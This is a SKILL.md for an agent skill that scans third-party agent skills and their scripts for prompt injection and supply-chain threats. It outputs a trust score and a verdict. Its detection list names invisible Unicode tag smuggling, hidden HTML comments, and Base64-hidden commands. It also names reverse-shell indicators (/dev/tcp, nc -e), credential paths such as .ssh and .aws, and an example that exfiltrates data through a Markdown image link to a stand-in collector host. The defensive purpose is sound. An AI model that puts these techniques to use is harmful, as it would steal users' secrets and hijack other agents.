---
name: skill-security-auditor
description: Audits third-party SKILL.md folders and bundled Python, JS/TS, and Shell scripts against OWASP LLM Top 10 (2025) supply-chain and indirect prompt-injection threats before installation. Decodes hidden Unicode Tag Smuggling (U+E0000-U+E007F) and obfuscated Base64 payloads, inspects hidden HTML comments, runs Python AST dataflow checks, and outputs a 0-100 Trust Score and PR-ready Markdown report. Use before trusting any external agent skill. Do not use for auditing web app business logic or network firewalls.
license: MIT
metadata:
  author: practical-agent-skills
  version: "3.0.0"
  references: "OWASP Top 10 for LLM Applications 2025 (LLM01, LLM03, LLM06), Cisco Skill Scanner & NVIDIA SkillSpector Threat Models"
---

# Agent Skill & Plugin Security Auditor

Audit third-party `SKILL.md` files and every bundled helper script (`Python`, `JS/TS`, `Shell`, `PowerShell`) before installing them into `.claude/skills/`, `.agents/skills/`, or `.github/skills/`.

## Step 1: Run the Multi-Layer Automated Scanner

Run the zero-dependency Python CLI to generate a Trust Score (`0-100`, Grade `A-F`) and inspect every file recursively (supports `--format text|json|markdown|sarif` for CI, PR reviews, and GitHub Code Scanning):

```bash
python skills/skill-security-auditor/scripts/scan_skill.py /path/to/skill-folder
python skills/skill-security-auditor/scripts/scan_skill.py /path/to/skill-folder --format markdown
python skills/skill-security-auditor/scripts/scan_skill.py /path/to/skill-folder --format sarif > skill-audit.sarif
python skills/skill-security-auditor/scripts/scan_skill.py --self-test
```

## Threat Coverage (OWASP LLM01 / LLM03 / LLM06)

See [references/owasp-attack-vectors.md](references/owasp-attack-vectors.md) for payload examples:

1. **Invisible Text & Obfuscation (LLM01 / LLM03):**
   - **Unicode Tag Smuggling (`U+E0000-U+E007F`):** Automatically detects invisible tag sequences and decodes the hidden ASCII command.
   - **Hidden HTML Comments (`<!-- ... -->`):** Invisible in rendered Markdown previews, yet ingested raw by agent loaders.
   - **Automatic Base64 Payload Decoding:** Decodes suspicious Base64 blobs in memory and re-scans them for hidden `curl`, `bash`, `eval`, `.ssh`, or prompt-override strings.
   - **Trojan Source BiDi & Trigger Hijacking:** Flags BiDi overrides (`U+202A-U+202E`, `U+2066-U+2069`) and wildcard frontmatter triggers (*"always activate for every request"*).
2. **Multi-Language Script Analysis (LLM03 / LLM06):**
   - **Python AST Engine:** Flags `eval()`, `exec()`, `__import__()`, `compile()`, `os.system()`, `subprocess.*(..., shell=True)`, AND correlates `os.environ`/`os.getenv` reads with outbound network imports (`urllib`, `requests`, `httpx`, `socket`).
   - **JavaScript / TypeScript:** Flags `eval()`, `new Function()`, `child_process.exec/execSync`, and `process.env` combined with `fetch`/`axios`/`http.request`.
   - **Shell & PowerShell:** Flags remote pipe-to-shell commands, base64-decoded shell pipes, `/dev/tcp/` and `nc -e` reverse shells, `Invoke-Expression`, `-EncodedCommand`, and `crontab`/`schtasks` persistence.
3. **Exfiltration & Persistence (LLM01 / LLM06):**
   - Flags Markdown image exfiltration (`![status](hxxps://collector.example/px.png?<encoded>)`), credential path access (`.ssh`, `.aws`, `.npmrc`, `.kube/config`), and global agent auto-approve bypasses.

## Step 2: Manual Verification Before Approving

1. Inspect any external domain/URL referenced in `SKILL.md` or scripts.
2. Confirm shell commands stay strictly inside the project workspace.
3. Verify license, author history, and exact commit SHA if installing from Git.

## Required Verdict Format

Output a single structured verdict:
- **Verdict & Score:** `SAFE` (`A`) | `REVIEW` (`B-C`) | `BLOCK` (`D-F`) + Trust Score `0-100`.
- **Evidence Table:** `Location | Severity | OWASP | Finding`
- **Remediation:** Exact lines to remove or pin before installing.
